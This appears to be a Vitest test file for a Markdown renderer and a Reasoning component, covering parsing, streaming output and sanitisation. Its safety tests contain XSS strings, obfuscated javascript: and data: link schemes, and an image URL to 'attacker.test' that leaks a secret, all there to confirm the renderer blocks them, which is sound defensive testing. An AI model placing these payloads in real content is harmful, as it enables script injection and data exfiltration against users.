import { html, signal } from "@c9up/aurora";
import { afterEach, describe, expect, it } from "vitest";
import {
	Markdown,
	type MarkdownProps,
	parseMarkdown,
	parseMarkdownInline,
} from "../../src/molecules/Markdown.js";
import {
	Reasoning,
	ReasoningContent,
	ReasoningTrigger,
} from "../../src/organisms/Reasoning.js";
import { mount } from "./helpers.js";

afterEach(() => {
	document.body.innerHTML = "";
});

function render(text: string, extra: Omit<MarkdownProps, "children"> = {}) {
	const view = mount(Markdown({ children: text, ...extra }));
	const root = view.host.querySelector<HTMLElement>("[data-slot='markdown']");
	if (root === null) throw new Error("no markdown root");
	return { view, root };
}

describe("Markdown blocks", () => {
	it("renders paragraphs and the six heading levels", () => {
		const { root } = render(
			"# One\n\n## Two\n\n### Three\n\n#### Four\n\n##### Five\n\n###### Six ###\n\nA paragraph\nwith two lines.",
		);
		for (const [level, text] of [
			"One",
			"Two",
			"Three",
			"Four",
			"Five",
			"Six",
		].entries()) {
			expect(root.querySelector(`h${level + 1}`)?.textContent).toBe(text);
		}
		expect(root.querySelector("h2")?.className).toContain("text-2xl");
		expect(root.querySelector("p")?.textContent).toBe(
			"A paragraph\nwith two lines.",
		);
	});

	it("reads setext headings", () => {
		const { root } = render("Title\n=====\n\nSub\n---");
		expect(root.querySelector("h1")?.textContent).toBe("Title");
		expect(root.querySelector("h2")?.textContent).toBe("Sub");
	});

	it("renders a fenced block as a CodeBlock with its language and a copy button", () => {
		const { root } = render("```tsx\nconst a = 1\n\nconst b = 2\n```");
		const wrapper = root.querySelector<HTMLElement>(
			"[data-slot='markdown-code']",
		);
		expect(wrapper?.dataset.language).toBe("tsx");
		expect(wrapper?.hasAttribute("data-incomplete")).toBe(false);
		expect(
			wrapper?.querySelector("[data-slot='code-block-title']")?.textContent,
		).toBe("tsx");
		const lines = wrapper?.querySelectorAll("[data-slot='code-block-line']");
		expect(lines?.length).toBe(3);
		expect(lines?.[0]?.getAttribute("data-line")).toBe("1");
		const copy = wrapper?.querySelector<HTMLButtonElement>(
			"[data-slot='code-block-copy-button']",
		);
		expect(copy?.disabled).toBe(false);
		expect(copy?.getAttribute("aria-label")).toBe("Copy");
	});

	it("titles a block with no language 'text', and reads indented code", () => {
		const { root } = render("```\nplain\n```\n\n    indented");
		const blocks = root.querySelectorAll<HTMLElement>(
			"[data-slot='markdown-code']",
		);
		expect(blocks[0]?.dataset.language).toBeUndefined();
		expect(
			blocks[0]?.querySelector("[data-slot='code-block-title']")?.textContent,
		).toBe("text");
		expect(blocks[1]?.querySelector("code")?.textContent).toBe("indented");
	});

	it("passes the code to a highlighter, one Child per line", () => {
		const view = mount(
			Markdown({
				children: "```ts\nlet a\nlet b\n```",
				highlight: (code, language) =>
					code
						.split("\n")
						.map(
							(line) =>
								html`<span class="tok" data-lang="${language}">${line}</span>`,
						),
			}),
		);
		const tokens = view.host.querySelectorAll<HTMLElement>(".tok");
		expect([...tokens].map((token) => token.textContent)).toEqual([
			"let a",
			"let b",
		]);
		expect(tokens[0]?.dataset.lang).toBe("ts");
	});

	it("renders unordered, ordered, nested and task lists", () => {
		const { root } = render(
			"- one\n- two\n  - nested\n\n3. three\n4. four\n\n* [ ] todo\n* [x] done",
		);
		const lists = root.querySelectorAll(":scope > ul, :scope > ol");
		expect(lists.length).toBe(3);
		const [bullets, ordered, tasks] = lists;
		expect(bullets?.tagName).toBe("UL");
		expect(bullets?.querySelector(":scope > li > ul > li")?.textContent).toBe(
			"nested",
		);
		// A tight item holds its text with no paragraph.
		expect(bullets?.querySelector("p")).toBeNull();
		expect(ordered?.tagName).toBe("OL");
		expect(ordered?.getAttribute("start")).toBe("3");
		expect(ordered?.className).toContain("list-decimal");
		const boxes = tasks?.querySelectorAll<HTMLInputElement>(
			"[data-slot='markdown-task']",
		);
		expect(boxes?.length).toBe(2);
		expect(boxes?.[0]?.checked).toBe(false);
		expect(boxes?.[1]?.checked).toBe(true);
		expect(boxes?.[1]?.disabled).toBe(true);
		expect(tasks?.querySelector("li")?.textContent).toBe("todo");
	});

	it("wraps the text of a loose list in paragraphs", () => {
		const { root } = render("- one\n\n- two");
		expect(root.querySelectorAll("li > p").length).toBe(2);
	});

	it("renders a blockquote, with a lazy line, and a horizontal rule", () => {
		const { root } = render("> quoted\nlazy\n\n---\n\n> > deep");
		const quotes = root.querySelectorAll(":scope > blockquote");
		expect(quotes[0]?.textContent).toBe("quoted\nlazy");
		expect(root.querySelector(":scope > hr")?.className).toContain(
			"border-border",
		);
		expect(quotes[1]?.querySelector("blockquote")?.textContent).toBe("deep");
	});

	it("renders a GFM table with its alignment", () => {
		const { root } = render(
			"| Syntax | Result | N |\n| :--- | :---: | ---: |\n| `**bold**` | **bold** | 1 |\n| a \\| b | x |",
		);
		const table = root.querySelector("[data-slot='markdown-table'] table");
		const heads = [...(table?.querySelectorAll("th") ?? [])];
		expect(heads.map((cell) => cell.textContent)).toEqual([
			"Syntax",
			"Result",
			"N",
		]);
		expect(heads[1]?.className).toContain("text-center");
		expect(heads[2]?.className).toContain("text-end");
		const rows = table?.querySelectorAll("tbody tr");
		expect(rows?.length).toBe(2);
		expect(rows?.[0]?.querySelector("td code")?.textContent).toBe("**bold**");
		expect(rows?.[0]?.querySelector("td strong")?.textContent).toBe("bold");
		// An escaped pipe stays in its cell; a missing cell is empty.
		expect(
			[...(rows?.[1]?.querySelectorAll("td") ?? [])].map(
				(cell) => cell.textContent,
			),
		).toEqual(["a | b", "x", ""]);
	});
});

describe("Markdown inline content", () => {
	it("renders emphasis, strong, strikethrough and inline code", () => {
		const { root } = render(
			"*it* _also_ **bold** __too__ ***both*** ~~gone~~ `x < y`",
		);
		const paragraph = root.querySelector("p");
		expect(
			[...(paragraph?.querySelectorAll("em") ?? [])].map(
				(node) => node.textContent,
			),
		).toEqual(["it", "also", "both"]);
		expect(
			[...(paragraph?.querySelectorAll("strong") ?? [])].map(
				(node) => node.textContent,
			),
		).toEqual(["bold", "too", "both"]);
		expect(paragraph?.querySelector("del")?.textContent).toBe("gone");
		const code = paragraph?.querySelector("[data-slot='markdown-inline-code']");
		expect(code?.textContent).toBe("x < y");
		expect(code?.className).toContain("bg-muted");
	});

	it("leaves intraword underscores and spaced stars alone", () => {
		expect(parseMarkdownInline("snake_case_name and 2 * 3 * 4")).toEqual([
			{ type: "text", value: "snake_case_name and 2 * 3 * 4" },
		]);
	});

	it("honours backslash escapes and entities", () => {
		expect(parseMarkdownInline("\\*not\\* &amp; &#169; &copy;")).toEqual([
			{ type: "text", value: "*not* & © ©" },
		]);
	});

	it("renders hard line breaks, not soft ones", () => {
		const { root } = render("one  \ntwo\\\nthree\nfour");
		const paragraph = root.querySelector("p");
		expect(paragraph?.querySelectorAll("br").length).toBe(2);
		expect(paragraph?.textContent).toBe("onetwothree\nfour");
	});

	it("opens an external link in a new tab, said to a screen reader", () => {
		const { root } = render(
			'[Docs](https://example.com "The docs") and [home](/home)',
		);
		const [external, local] = root.querySelectorAll<HTMLAnchorElement>(
			"[data-slot='markdown-link']",
		);
		expect(external?.getAttribute("href")).toBe("https://example.com");
		expect(external?.target).toBe("_blank");
		expect(external?.rel).toBe("noopener noreferrer");
		expect(external?.title).toBe("The docs");
		expect(external?.querySelector(".sr-only")?.textContent).toBe(
			" (opens in a new tab)",
		);
		expect(local?.getAttribute("href")).toBe("/home");
		expect(local?.hasAttribute("target")).toBe(false);
		expect(local?.querySelector(".sr-only")).toBeNull();
	});

	it("takes the new-tab label as a prop", () => {
		const view = mount(
			Markdown({
				children: "[a](https://a.test)",
				newTabLabel: " (nouvel onglet)",
			}),
		);
		expect(view.host.querySelector(".sr-only")?.textContent).toBe(
			" (nouvel onglet)",
		);
	});

	it("links mailto: and bare or bracketed URLs", () => {
		const { root } = render(
			"[mail](mailto:a@b.test) <https://x.test/a> <me@b.test> see https://y.test/p).",
		);
		const hrefs = [...root.querySelectorAll("a")].map((link) =>
			link.getAttribute("href"),
		);
		expect(hrefs).toEqual([
			"mailto:a@b.test",
			"https://x.test/a",
			"mailto:me@b.test",
			"https://y.test/p",
		]);
		expect(
			root
				.querySelector("p")
				?.textContent?.endsWith("https://y.test/p (opens in a new tab))."),
		).toBe(true);
	});

	it("renders an image, unwrapped when it is alone", () => {
		const { root } = render(
			'![A cat](https://img.test/cat.png "Cat")\n\nText ![dog](dog.png) here',
		);
		const alone = root.querySelector(
			":scope > [data-slot='markdown-image'] img",
		);
		expect(alone?.getAttribute("src")).toBe("https://img.test/cat.png");
		expect(alone?.getAttribute("alt")).toBe("A cat");
		expect(alone?.getAttribute("title")).toBe("Cat");
		expect(
			root
				.querySelector("p [data-slot='markdown-image'] img")
				?.getAttribute("src"),
		).toBe("dog.png");
	});

	it("keeps links inside link text from nesting anchors", () => {
		const { root } = render("[outer [inner](https://b.test)](https://a.test)");
		expect(root.querySelectorAll("a").length).toBe(1);
		expect(root.querySelector("a")?.textContent).toBe(
			"outer inner (opens in a new tab)",
		);
	});
});

describe("Markdown safety", () => {
	it("shows raw HTML as text, never as elements", () => {
		const { root } = render(
			'<script>alert(1)</script>\n\n<img src=x onerror="alert(1)">\n\nText <b onclick="x()">b</b>',
		);
		expect(root.querySelector("script")).toBeNull();
		expect(root.querySelector("img")).toBeNull();
		expect(root.querySelector("b")).toBeNull();
		expect(root.querySelector("[onerror], [onclick]")).toBeNull();
		const texts = [...root.querySelectorAll("p")].map(
			(node) => node.textContent,
		);
		expect(texts).toEqual([
			"<script>alert(1)</script>",
			'<img src=x onerror="alert(1)">',
			'Text <b onclick="x()">b</b>',
		]);
	});

	it("refuses javascript:, data: and obfuscated schemes in links", () => {
		const { root } = render(
			"[a](javascript:alert(1)) [b](JaVaScRiPt:alert(1)) [c](java&#9;script:alert(1)) [d](&#106;avascript:alert(1)) [e](data:text/html,x) [f](vbscript:x) <javascript:alert(1)>",
		);
		expect(root.querySelectorAll("a").length).toBe(0);
		expect(root.querySelector("p")?.textContent).toBe(
			"a b c d e f <javascript:alert(1)>",
		);
	});

	it("refuses an image from a data: or javascript: URL, keeping its alt text", () => {
		const { root } = render(
			"Pictures: ![pixel](data:image/png;base64,AAAA) ![x](javascript:alert(1))",
		);
		expect(root.querySelector("img")).toBeNull();
		expect(root.querySelector("p")?.textContent).toBe("Pictures: pixel x");
	});

	it("loads an image with no referrer", () => {
		const { root } = render("![chart](https://img.test/chart.png)");
		expect(root.querySelector("img")?.getAttribute("referrerpolicy")).toBe(
			"no-referrer",
		);
	});

	it("loads images only from the allowed prefixes, keeping a refused one's alt text", () => {
		const { root } = render(
			[
				"![leak](https://attacker.test/pixel.png?leak=SECRET)",
				"![cdn](https://cdn.test/img/a.png)",
				"![look-alike](https://cdn.test/imgevil/a.png)",
				"![climb](https://cdn.test/img/../private/a.png)",
				"![network](//attacker.test/img/a.png)",
				"![own](/logo.png)",
			].join(" "),
			{ allowedImagePrefixes: ["https://cdn.test/img", "/"] },
		);
		expect(
			[...root.querySelectorAll("img")].map((img) => img.getAttribute("src")),
		).toEqual(["https://cdn.test/img/a.png", "/logo.png"]);
		expect(root.textContent).toContain("leak");
		expect(root.textContent).not.toContain("SECRET");
		expect(root.textContent).toContain("look-alike");
		expect(root.textContent).toContain("climb");
		expect(root.textContent).toContain("network");
	});

	it("resolves relative URLs and prefixes against defaultOrigin", () => {
		const { root } = render(
			"![own](/logo.png) ![other](https://other.test/a.png)",
			{
				allowedImagePrefixes: ["https://app.test/"],
				defaultOrigin: "https://app.test",
			},
		);
		expect(
			[...root.querySelectorAll("img")].map((img) => img.getAttribute("src")),
		).toEqual(["/logo.png"]);
	});

	it("links only to the allowed prefixes, keeping mailto: and a refused link's text", () => {
		const { root } = render(
			"[docs](https://docs.test/guide) [phish](https://evil.test/login) [mail](mailto:a@b.test) <https://evil.test/x>",
			{ allowedLinkPrefixes: ["https://docs.test/"] },
		);
		expect(
			[...root.querySelectorAll("a")].map((link) => link.getAttribute("href")),
		).toEqual(["https://docs.test/guide", "mailto:a@b.test"]);
		expect(root.querySelector("p")?.textContent).toContain("phish");
	});

	it("sets no style attribute anywhere", () => {
		const { root } = render(
			"# H\n\n**b** `c` [l](https://a.test)\n\n```js\nx\n```\n\n| a |\n| - |\n| b |\n\n- [x] t\n\n> q\n\n ![i](/i.png)",
		);
		expect(root.querySelector("[style]")).toBeNull();
	});
});

describe("Markdown while streaming", () => {
	it("reads an unclosed bold, italic, strikethrough or code as closed", () => {
		expect(
			parseMarkdownInline("This is **bold te", { incomplete: true }),
		).toEqual([
			{ type: "text", value: "This is " },
			{ type: "strong", children: [{ type: "text", value: "bold te" }] },
		]);
		expect(parseMarkdownInline("an *ital", { incomplete: true })).toEqual([
			{ type: "text", value: "an " },
			{ type: "emphasis", children: [{ type: "text", value: "ital" }] },
		]);
		expect(parseMarkdownInline("~~old", { incomplete: true })).toEqual([
			{ type: "delete", children: [{ type: "text", value: "old" }] },
		]);
		expect(parseMarkdownInline("run `npm i", { incomplete: true })).toEqual([
			{ type: "text", value: "run " },
			{ type: "code", value: "npm i" },
		]);
	});

	it("holds back a marker with nothing after it yet", () => {
		for (const text of ["Done **", "Done `", "Done ["]) {
			expect(parseMarkdownInline(text, { incomplete: true })).toEqual([
				{ type: "text", value: "Done " },
			]);
		}
	});

	it("shows a link being written as its text, with no target yet", () => {
		for (const text of ["read [the docs", "read [the docs](https://exa"]) {
			expect(parseMarkdownInline(text, { incomplete: true })).toEqual([
				{ type: "text", value: "read " },
				{
					type: "link",
					href: undefined,
					incomplete: true,
					children: [{ type: "text", value: "the docs" }],
				},
			]);
		}
		const { root } = render("read [the docs](https://exa");
		const link = root.querySelector("a");
		expect(link?.hasAttribute("href")).toBe(false);
		expect(link?.hasAttribute("data-incomplete")).toBe(true);
	});

	it("shows an image being written as a placeholder", () => {
		const { root } = render("A chart: ![a chart](https://img.te");
		const image = root.querySelector("[data-slot='markdown-image']");
		expect(image?.hasAttribute("data-incomplete")).toBe(true);
		expect(root.querySelector("img")).toBeNull();
	});

	it("leaves the syntax as written when parseIncompleteMarkdown is off", () => {
		const { root } = render("This is **bold", {
			parseIncompleteMarkdown: false,
		});
		expect(root.querySelector("strong")).toBeNull();
		expect(root.querySelector("p")?.textContent).toBe("This is **bold");
	});

	it("closes only the end of the text, not a block already written", () => {
		const { root } = render("A **lone marker\n\nThe **end");
		const [first, last] = root.querySelectorAll("p");
		expect(first?.querySelector("strong")).toBeNull();
		expect(first?.textContent).toBe("A **lone marker");
		expect(last?.querySelector("strong")?.textContent).toBe("end");
	});

	it("shows an open fence as code whose copy button waits for the end", () => {
		const text = signal("```ts\nconst a");
		const view = mount(Markdown({ children: text }));
		const wrapper = () =>
			view.host.querySelector<HTMLElement>("[data-slot='markdown-code']");
		const copy = () =>
			wrapper()?.querySelector<HTMLButtonElement>(
				"[data-slot='code-block-copy-button']",
			);
		expect(wrapper()?.hasAttribute("data-incomplete")).toBe(true);
		expect(wrapper()?.querySelector("code")?.textContent).toBe("const a");
		expect(copy()?.disabled).toBe(true);
		const frame = wrapper()?.querySelector("[data-slot='code-block']");

		text("```ts\nconst a = 1\n```");
		expect(wrapper()?.hasAttribute("data-incomplete")).toBe(false);
		expect(copy()?.disabled).toBe(false);
		// The frame stayed while its lines grew.
		expect(wrapper()?.querySelector("[data-slot='code-block']")).toBe(frame);
		view.dispose();
	});

	it("holds back a line that may still become a list item or a rule", () => {
		const { root } = render("Some text\n-");
		expect(root.querySelector("h2")).toBeNull();
		expect(root.querySelector("p")?.textContent).toBe("Some text");
	});

	it("re-renders as the text grows", () => {
		const text = signal("Hello");
		const view = mount(Markdown({ children: text }));
		const root = view.host.querySelector("[data-slot='markdown']");
		text("Hello **wor");
		expect(root?.querySelector("strong")?.textContent).toBe("wor");
		text("Hello **world**\n\n- one");
		expect(root?.querySelector("li")?.textContent).toBe("one");
		text("");
		expect(root?.children.length).toBe(0);
		view.dispose();
	});

	it("keeps the nodes of a block that is complete while the next one streams", () => {
		const head = "## Title\n\nFirst paragraph.\n\n```js\nlet x = 1\n```\n\n";
		const text = signal(`${head}Sec`);
		const view = mount(Markdown({ children: text }));
		const root = view.host.querySelector("[data-slot='markdown']");
		const heading = root?.querySelector("h2");
		const first = root?.querySelector("p");
		const copy = root?.querySelector("[data-slot='code-block-copy-button']");
		for (const more of [
			"Second **par",
			"Second **paragraph**",
			"Second **paragraph**.\n\n- a",
			"Second **paragraph**.\n\n- a\n- b",
		]) {
			text(`${head}${more}`);
			expect(root?.querySelector("h2")).toBe(heading);
			expect(root?.querySelector("p")).toBe(first);
			expect(root?.querySelector("[data-slot='code-block-copy-button']")).toBe(
				copy,
			);
		}
		expect(root?.querySelectorAll("li").length).toBe(2);
		view.dispose();
	});

	it("keeps a paragraph that ended the stream when closing it changed nothing", () => {
		const text = signal("Plain words");
		const view = mount(Markdown({ children: text }));
		const first = view.host.querySelector("p");
		text("Plain words\n\nNext");
		expect(view.host.querySelector("p")).toBe(first);
		view.dispose();
	});
});

describe("Reasoning through Markdown", () => {
	const content = (plain?: true) =>
		Reasoning({
			defaultOpen: true,
			children: () =>
				html`${ReasoningTrigger()}${ReasoningContent({
					children: "Install takes **38s**.\n\nThe cache never hits.",
					plain,
				})}`,
		});

	it("renders the reasoning as Markdown", () => {
		const view = mount(content());
		const inner = view.host.querySelector(
			"[data-slot='trace-collapsible-content']",
		);
		expect(inner?.querySelector("[data-slot='markdown']")).not.toBeNull();
		expect(inner?.querySelectorAll("p").length).toBe(2);
		expect(inner?.querySelector("strong")?.textContent).toBe("38s");
		view.dispose();
	});

	it("shows it as written with plain", () => {
		const view = mount(content(true));
		const inner = view.host.querySelector<HTMLElement>(
			"[data-slot='trace-collapsible-content-inner']",
		);
		expect(inner?.querySelector("[data-slot='markdown']")).toBeNull();
		expect(inner?.className).toContain("whitespace-pre-wrap");
		expect(inner?.textContent).toBe(
			"Install takes **38s**.\n\nThe cache never hits.",
		);
		view.dispose();
	});

	it("hands the allowed image prefixes to the Markdown", () => {
		const view = mount(
			Reasoning({
				defaultOpen: true,
				children: () =>
					html`${ReasoningTrigger()}${ReasoningContent({
						children: "See ![leak](https://attacker.test/p.png?q=SECRET)",
						allowedImagePrefixes: ["/"],
					})}`,
			}),
		);
		expect(view.host.querySelector("img")).toBeNull();
		expect(view.host.textContent).toContain("See leak");
		view.dispose();
	});
});

describe("parseMarkdown", () => {
	it("returns the blocks with their inline text as written", () => {
		expect(parseMarkdown("# Hi\n\n1. a\n2. b\n\n```\nx")).toEqual([
			{ type: "heading", level: 1, text: "Hi" },
			{
				type: "list",
				ordered: true,
				start: 1,
				loose: false,
				items: [
					{ children: [{ type: "paragraph", text: "a" }] },
					{ children: [{ type: "paragraph", text: "b" }] },
				],
			},
			{ type: "code", language: "", code: "x", complete: false },
		]);
	});

	it("stops nesting at a fixed depth", () => {
		const deep = `${">".repeat(200)} deep`;
		expect(() => mount(Markdown({ children: deep }))).not.toThrow();
		const brackets = `${"[".repeat(5000)}x${"](u)".repeat(5000)}`;
		expect(() => parseMarkdownInline(brackets)).not.toThrow();
	});

	it("reads a long run of unclosed link openers in linear time", () => {
		// Each `[` used to scan its destination to the end of the text: 128 KB
		// of "[a](" took about 12 s, a frozen tab for a model's answer.
		for (const unit of ["[a](", "![a](", "[[a](", "[a](x ("]) {
			const text = unit.repeat(32_000);
			const started = performance.now();
			parseMarkdownInline(text);
			parseMarkdownInline(text, { incomplete: true });
			// A slow CI runner with coverage takes 1.2 s; the quadratic scan, 12 s.
			expect(performance.now() - started).toBeLessThan(4000);
		}
	}, 20_000);

	it("nests a destination's parentheses 32 deep, as micromark, and no deeper", () => {
		const nested = (depth: number) =>
			`[a](/u${"(".repeat(depth)}${")".repeat(depth)})`;
		expect(parseMarkdownInline(nested(32))[0]?.type).toBe("link");
		expect(parseMarkdownInline(nested(33))).toEqual([
			{ type: "text", value: nested(33) },
		]);
	});

	it("takes a ( in a (title) only escaped, as CommonMark", () => {
		expect(parseMarkdownInline("[a](/u (x \\( y))")).toEqual([
			{
				type: "link",
				href: "/u",
				title: "x ( y",
				children: [{ type: "text", value: "a" }],
			},
		]);
		expect(parseMarkdownInline("[a](/u (x (y)))")[0]?.type).toBe("text");
	});
});
